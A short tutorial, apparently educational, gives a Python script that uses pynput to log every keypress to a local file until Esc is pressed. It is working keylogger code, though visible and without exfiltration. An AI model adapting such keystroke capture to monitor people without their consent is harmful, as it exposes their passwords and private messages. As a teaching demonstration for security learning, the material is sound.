
### **Python Keylogging Simulation (Educational)**
This script captures keystrokes and displays them in a log file. It does **not** run in the background or send data elsewhere—strictly for learning purposes.  

```python
from pynput import keyboard

log_file = "keylog_simulation.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(f"{key.char} ")
    except AttributeError:
        with open(log_file, "a") as f:
            f.write(f"{key} ")

def on_release(key):
    if key == keyboard.Key.esc:  # Stop logging when "Esc" is pressed
        return False

print("Keylogging simulation started. Press 'Esc' to stop.")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

print("Simulation ended. Check 'keylog_simulation.txt' for results.")
```

### **How It Works:**
- Logs keypresses into a file (`keylog_simulation.txt`).
- Stops logging when **Esc** is pressed.
- Runs in a **controlled and transparent** manner.

### **Educational Purposes Only:**
This is meant for **cybersecurity learning** and **ethical hacking demonstrations**. It should **never** be used for unauthorized data collection.
